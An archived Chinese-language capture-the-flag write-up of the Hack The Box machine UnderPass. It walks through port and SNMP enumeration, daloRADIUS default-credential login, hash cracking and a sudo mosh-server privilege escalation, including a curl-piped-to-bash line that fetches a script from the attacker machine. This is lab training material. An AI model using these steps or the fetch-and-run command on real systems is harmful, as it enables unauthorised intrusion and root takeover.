---
title: HTB_UnderPass
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/htbunderpass-1xg2cp.html
published_at: '2025-04-10'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- htb
- 渗透
summary: HTB_UnderPass信息收集Nmap先扫描一下开放端口 开放了这两个端口，先将80端口的域名添加到/etc/hosts 访问一下，是一个apache2的默认页面 刚刚默认扫描的是TCP协议的，再扫描一下UDP协议下开放的端口号
  这里UDP协议本来就不太可靠，所以选择T3进行扫描 ​nmap -sU underpa...
license: 版权归原作者所有
content_hash: sha256:908d2bcebd44efb3bc1a3a5ce2e496d2854ed60bffad2cebd7e6fc6640c5ca1c
---

> **原文标题**：HTB_UnderPass
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/htbunderpass-1xg2cp.html>
> **发布日期**：2025-04-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

## Nmap

先扫描一下开放端口

![image](./images/01.webp)

开放了这两个端口，先将80端口的域名添加到/etc/hosts

访问一下，是一个apache2的默认页面

刚刚默认扫描的是TCP协议的，再扫描一下UDP协议下开放的端口号

这里UDP协议本来就不太可靠，所以选择T3进行扫描

​`nmap -sU underpass.htb -T3`​

![image](./images/02.webp)

UDP开放端口：161，开启服务SNMP

## SNMP

​`snmp-check 10.10.11.48`​

![image](./images/03.webp)

发现了两个信息

1.Web 服务运行着 daloradius

2.用户名为[steve@uderpass.htb](mailto:steve@uderpass.htb)

## Dirsearch

​`dirsearch -u http://underpass.htb/daloradius`​

![image](./images/04.webp)

再扫描一下app目录

​`dirsearch -u http://underpass.htb/daloradius/app`​

![image](./images/05.webp)

扫出来了一个登录界面

![image](./images/06.webp)

但这只是用户登录界面，更想要找的是后台

所以可能是字典的问题，导致没有扫描出来后台目录，换一个更全的字典

![image](./images/07.webp)

又扫描出来了一个目录

再进行进一步的扫描

![image](./images/08.webp)

后台管理系统一般有默认密码，可以上网上搜一下，如果在断网的环境下应该也会存在某个目录下面，可以找一下

默认密码为

```
username: administrator
password: radius
```

成功登陆

![image](./images/09.webp)

# 进入后台管理系统

在User Listing发现了一个用户名和密码

![image](./images/10.webp)

将Password存入`underpass.hash`​用hashcat进行破解

​`hashcat -a 0 -m 0 underpass.hash /home/dream/桌面/rockyou.txt`​

![image](./images/11.webp)

破解成功

成功登陆，拿到第一个flag

![image](./images/12.webp)

# 提权

先尝试一下`sudo -l`​

![image](./images/13.webp)

执行`sudo /usr/bin/mosh-server bash`​

![image](./images/14.webp)

提权失败

在试探了多种方式后无果，准备用linpeas.sh

在攻击机上下载linpeas.sh，进入所在目录，开启监听

​`python3 -m http.server 8000`​

然后在靶机上

​`curl http://攻击机ip:8000/linpeas.sh | bash`​

发现

![image](./images/15.webp)

所以兜兜转转还是它有问题

查看mosh

![image](./images/16.webp)

- 当前用户 `svcMosh`​ **具有 sudo 执行** **​`/usr/bin/mosh-server`​**​ **的权限**（免密码 `NOPASSWD`​）。
- 因此通过自定义 `--server="sudo /usr/bin/mosh-server"`​

可以让 mosh-client 连接自己，并以 sudo 权限运行 mosh-server

​`mosh --server="sudo /usr/bin/mosh-server" localhost`​

成功连接

![image](./images/17.webp)

‍
